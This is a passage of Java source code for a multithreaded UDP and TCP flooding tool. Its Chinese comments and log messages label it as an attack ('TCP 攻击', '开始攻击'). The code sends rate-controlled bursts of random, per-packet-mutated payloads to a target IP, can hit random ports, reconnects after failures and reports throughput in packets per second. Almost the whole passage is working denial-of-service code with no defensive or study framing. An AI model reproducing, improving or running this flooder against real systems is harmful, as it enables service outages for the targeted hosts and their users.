            channel = openUdpChannel(bindAddr, bindPort, tag, stats);
            InetSocketAddress dest = new InetSocketAddress(cfg.targetIP, cfg.targetPort);

            while (!Thread.currentThread().isInterrupted() && localAttempts < perThreadQuota) {
                int toSend = (int) Math.min(cfg.burstSize, perThreadQuota - localAttempts);
                if (toSend <= 0) break;

                try {
                    limiter.acquire(toSend);
                } catch (InterruptedException e) {
                    Thread.currentThread().interrupt();
                    break;
                }

                for (int j = 0; j < toSend; j++) {
                    if (Thread.currentThread().isInterrupted()) break;
                    if (localAttempts >= perThreadQuota) break;
                    if (!stats.reserveAttempt(cfg.totalPackets)) return;
                    localAttempts++;

                    byte[] payload = pool.get((int)(packetCounter % pool.size()));
                    if (cfg.varyPayload) mutatePayload(payload, packetCounter, rnd);
                    packetCounter++;

                    InetSocketAddress targetAddr;
                    if (cfg.randomTargetPort) {
                        int port = rnd.nextInt(1, 65536);
                        targetAddr = portAddresses[port];
                    } else {
                        targetAddr = dest;
                    }

                    SendResult r = sendUdpWithRetry(channel, payload, targetAddr,
                                                     cfg.maxRetries, tag, stats);
                    if (r == SendResult.OK) {
                        sent++;
                        bytes += cfg.totalWireBytes;
                        consecutiveFail = 0;
                    } else if (r == SendResult.INTERRUPTED) {
                        interrupted = true;
                        break;
                    } else {
                        dropped++;
                        consecutiveFail++;
                        if (consecutiveFail >= 3) {
                            try {
                                long backoffMs = Math.min(1000, 10L << Math.min(consecutiveFail - 3, 6));
                                Thread.sleep(backoffMs);
                            } catch (InterruptedException e) {
                                Thread.currentThread().interrupt();
                                interrupted = true;
                                break;
                            }
                            if (channel == null || !channel.isOpen()) {
                                if (channel != null) {
                                    try { channel.close(); } catch (IOException ignored) {}
                                }
                                try {
                                    channel = openUdpChannel(bindAddr, bindPort, tag, stats);
                                } catch (IOException e) {
                                    stats.recordError("io", tag, "重开失败: " + e.getMessage());
                                    break;
                                }
                            }
                        }
                    }
                }
                if (interrupted) break;

                long dSent = sent - lastReportSent;
                long dBytes = bytes - lastReportBytes;
                long dDropped = dropped - lastReportDropped;
                if (dSent > 0) stats.sent.add(dSent);
                if (dBytes > 0) stats.bytesSent.add(dBytes);
                if (dDropped > 0) stats.dropped.add(dDropped);
                lastReportSent = sent;
                lastReportBytes = bytes;
                lastReportDropped = dropped;
            }

            long dSent = sent - lastReportSent;
            long dBytes = bytes - lastReportBytes;
            long dDropped = dropped - lastReportDropped;
            if (dSent > 0) stats.sent.add(dSent);
            if (dBytes > 0) stats.bytesSent.add(dBytes);
            if (dDropped > 0) stats.dropped.add(dDropped);

        } catch (Exception e) {
            if (!Thread.currentThread().isInterrupted()) {
                stats.recordError("other", tag, "fatal: " + e.getClass().getSimpleName()
                        + " (" + e.getMessage() + ")");
            }
        } finally {
            if (channel != null) {
                try { channel.close(); } catch (IOException ignored) {}
            }
        }
    }

    // ==================== TCP 攻击 ====================
    static void runTcpAttack(Config cfg, Stats stats, GlobalRateLimiter limiter,
                              List<InetAddress> localAddresses, Logger logger) throws Exception {
        ExecutorService executor = Executors.newFixedThreadPool(cfg.numThreads);
        List<Future<?>> futures = new ArrayList<>();
        long perThread = cfg.totalPackets / cfg.numThreads;
        long extra = cfg.totalPackets % cfg.numThreads;

        for (int i = 0; i < cfg.numThreads; i++) {
            long quota = perThread + (i < extra ? 1 : 0);
            final int threadId = i;
            futures.add(executor.submit(() ->
                    tcpWorker(threadId, quota, cfg, stats, limiter, localAddresses, logger)));
        }
        logger.log("[+] 开始攻击，Ctrl+C 停止");
        monitorProgress(cfg, stats, futures, executor, logger);
    }

    static void tcpWorker(int threadId, long perThreadQuota, Config cfg, Stats stats,
                          GlobalRateLimiter limiter,
                          List<InetAddress> localAddresses, Logger logger) {
        String tag = "T" + threadId;
        ThreadLocalRandom rnd = ThreadLocalRandom.current();

        InetAddress bindAddr = null;
        if (cfg.bindLocal && !localAddresses.isEmpty()) {
            bindAddr = localAddresses.get(threadId % localAddresses.size());
        }

        byte[] payload = new byte[cfg.payloadSize];
        rnd.nextBytes(payload);

        long sent = 0, bytes = 0, dropped = 0, localAttempts = 0;
        long lastReportSent = 0, lastReportBytes = 0, lastReportDropped = 0;
        int consecutiveFail = 0;

        while (!Thread.currentThread().isInterrupted() && localAttempts < perThreadQuota) {
            int toSend = (int) Math.min(cfg.burstSize, perThreadQuota - localAttempts);
            if (toSend <= 0) break;

            try {
                limiter.acquire(toSend);
            } catch (InterruptedException e) {
                Thread.currentThread().interrupt();
                break;
            }

            for (int j = 0; j < toSend; j++) {
                if (Thread.currentThread().isInterrupted()) break;
                if (localAttempts >= perThreadQuota) break;
                if (!stats.reserveAttempt(cfg.totalPackets)) return;
                localAttempts++;

                try (Socket s = new Socket()) {
                    if (bindAddr != null) s.bind(new InetSocketAddress(bindAddr, 0));
                    s.setSoTimeout(500);
                    s.connect(new InetSocketAddress(cfg.targetIP, cfg.targetPort), 1000);
                    OutputStream os = s.getOutputStream();
                    os.write(payload);
                    os.flush();
                    sent++;
                    bytes += cfg.totalWireBytes;
                    consecutiveFail = 0;
                } catch (PortUnreachableException e) {
                    if (Thread.currentThread().isInterrupted()) break;
                    stats.recordError("port_unreach", tag, e.getMessage());
                    dropped++;
                    consecutiveFail++;
                } catch (IOException e) {
                    if (Thread.currentThread().isInterrupted()) break;
                    stats.recordError("io", tag, e.getMessage());
                    dropped++;
                    consecutiveFail++;
                }

                if (consecutiveFail >= 3) {
                    try {
                        long backoffMs = Math.min(1000, 10L << Math.min(consecutiveFail - 3, 6));
                        Thread.sleep(backoffMs);
                    } catch (InterruptedException e) {
                        Thread.currentThread().interrupt();
                        return;
                    }
                }
            }

            long dSent = sent - lastReportSent;
            long dBytes = bytes - lastReportBytes;
            long dDropped = dropped - lastReportDropped;
            if (dSent > 0) stats.sent.add(dSent);
            if (dBytes > 0) stats.bytesSent.add(dBytes);
            if (dDropped > 0) stats.dropped.add(dDropped);
            lastReportSent = sent;
            lastReportBytes = bytes;
            lastReportDropped = dropped;
        }

        long dSent = sent - lastReportSent;
        long dBytes = bytes - lastReportBytes;
        long dDropped = dropped - lastReportDropped;
        if (dSent > 0) stats.sent.add(dSent);
        if (dBytes > 0) stats.bytesSent.add(dBytes);
        if (dDropped > 0) stats.dropped.add(dDropped);
    }

    // ==================== 进度监控 ====================
    static void monitorProgress(Config cfg, Stats stats, List<Future<?>> futures,
                                 ExecutorService executor, Logger logger) throws Exception {
        long start = System.currentTimeMillis();
        long lastReport = start;
        long lastReportSent = 0;

        while (true) {
            long now = System.currentTimeMillis();
            long elapsed = now - start;
            long attempts = stats.attempts.get();
            long sent = stats.sent.longValue();

            if (attempts >= cfg.totalPackets) break;
            if (cfg.duration > 0 && elapsed / 1000 >= cfg.duration) break;

            if (now - lastReport >= 1000) {
                long deltaSent = sent - lastReportSent;
                double dt = (now - lastReport) / 1000.0;
                double inst = deltaSent / dt;
                double avg = elapsed > 0 ? sent / (elapsed / 1000.0) : 0;
                double gb = stats.bytesSent.longValue() / (1024.0 * 1024 * 1024);
                logger.log(String.format(
                        "[+] sent=%d attempts=%d  data=%.4fGB  rate=%.0fpps  inst=%.0fpps  drop=%d  err=%d",
                        sent, attempts, gb, avg, inst,
                        stats.dropped.longValue(), stats.totalErrors()));
                lastReport = now;
                lastReportSent = sent;
            }
            Thread.sleep(100);
        }

        for (Future<?> f : futures) f.cancel(true);
        executor.shutdownNow();
        for (Future<?> f : futures) {
            try { f.get(2, TimeUnit.SECONDS); }
            catch (Exception ignored) { }
        }
    }

    // ==================== 最终统计 ====================
    static void printFinalStats(Config cfg, Stats stats, long elapsed, Logger logger) {
        long sent = stats.sent.longValue();
        long attempts = stats.attempts.get();
        long dropped = stats.dropped.longValue();
        long bytes = stats.bytesSent.longValue();
        double gb = bytes / (1024.0 * 1024 * 1024);
        double rate = elapsed > 0 ? sent / (elapsed / 1000.0) : 0;

        logger.log("");
        logger.log("[=] 完成:");
        logger.log("    发送包数:     " + sent);
        logger.log("    丢弃包数:     " + dropped);
        logger.log("    总尝试数:     " + attempts + " / " + cfg.totalPackets);
        logger.log("    总数据量:     " + String.format("%.4f", gb) + " GB");
        logger.log("    耗时:         " + String.format("%.2f", elapsed / 1000.0) + "s");
        logger.log("    平均速率:     " + String.format("%.1f", rate) + " pps");
        logger.log("    错误:         bind=" + stats.errBind.longValue()
                + " port-unreach=" + stats.errPortUnreach.longValue()
                + " io=" + stats.errIO.longValue()
                + " other=" + stats.errOther.longValue()
                + " (日志抑制=" + stats.errorLimiter.suppressed() + ")");
        List<String> errs = stats.snapshotErrors();
        if (!errs.isEmpty()) {
            logger.log("    最近错误:");
            for (String e : errs) logger.log("      " + e);
        }
    }

    // ==================== UDP 发送 ====================
    enum SendResult { OK, FAILED, INTERRUPTED }

    static SendResult sendUdpWithRetry(DatagramChannel channel, byte[] payload,
                                        SocketAddress target, int maxRetries,
                                        String tag, Stats stats) {
        ByteBuffer buf = ByteBuffer.wrap(payload);
        int attempt = 0;
        while (attempt <= maxRetries) {
            if (Thread.currentThread().isInterrupted()) return SendResult.INTERRUPTED;
            try {
                buf.clear();
                int written = channel.send(buf, target);
                if (written > 0) return SendResult.OK;
            } catch (ClosedByInterruptException e) {
                return SendResult.INTERRUPTED;
            } catch (java.nio.channels.AsynchronousCloseException e) {
                return SendResult.INTERRUPTED;
            } catch (PortUnreachableException e) {
                if (Thread.currentThread().isInterrupted()) return SendResult.INTERRUPTED;
                stats.recordError("port_unreach", tag, target.toString());
            } catch (IOException e) {
                if (Thread.currentThread().isInterrupted()) return SendResult.INTERRUPTED;
                stats.recordError("io", tag, e.getMessage());
            } catch (Exception e) {
                if (Thread.currentThread().isInterrupted()) return SendResult.INTERRUPTED;
                stats.recordError("other", tag, e.getClass().getSimpleName()
                        + " (" + e.getMessage() + ")");
            }
            attempt++;
        }
        return SendResult.FAILED;
    }

    // ==================== UDP 通道 ====================
    static DatagramChannel openUdpChannel(InetAddress bindAddr, int bindPort,
                                            String tag, Stats stats) throws IOException {
        DatagramChannel channel = DatagramChannel.open();
        channel.configureBlocking(true);
        DatagramSocket socket = channel.socket();
        try {
            socket.setReuseAddress(true);
            try { socket.setSendBufferSize(4 * 1024 * 1024); }
            catch (SocketException ignored) { }
        } catch (SocketException ignored) { }
        if (bindAddr != null || bindPort > 0) {
            try {
                InetAddress addr = bindAddr != null ? bindAddr : InetAddress.getByName("0.0.0.0");
                socket.bind(new InetSocketAddress(addr, bindPort));
            } catch (BindException e) {
                stats.recordError("bind", tag, bindAddr + ":" + bindPort + " - " + e.getMessage());
            }
        }
        return channel;
    }

    // ==================== 载荷 ====================
    static List<byte[]> buildVariantPool(int baseSize, int poolSize, boolean vary, Random rnd) {
        List<byte[]> pool = new ArrayList<>(poolSize);
        if (!vary) {
            byte[] one = new byte[baseSize];
            rnd.nextBytes(one);
            pool.add(one);
            return pool;
        }
        int delta = Math.max(1, baseSize / 10);
        for (int i = 0; i < poolSize; i++) {
            int len = baseSize - delta + rnd.nextInt(delta * 2 + 1);
            if (len < MIN_PAYLOAD) len = MIN_PAYLOAD;
            if (len > MAX_PAYLOAD) len = MAX_PAYLOAD;
            byte[] p = new byte[len];
            rnd.nextBytes(p);
            pool.add(p);
        }
        return pool;
    }

    static void mutatePayload(byte[] payload, long counter, Random rnd) {
        int n = payload.length;
        if (n >= 8) {
            long c = counter;
            for (int b = 0; b < 8; b++) {
                payload[n - 1 - b] = (byte)(c & 0xFF);
                c >>>= 8;
            }
        }
        if (n >= 24) {
            for (int b = 0; b < 16; b++) {
                int idx = 4 + b;
                payload[idx] ^= (byte) rnd.nextInt(256);
            }
        }
    }
}
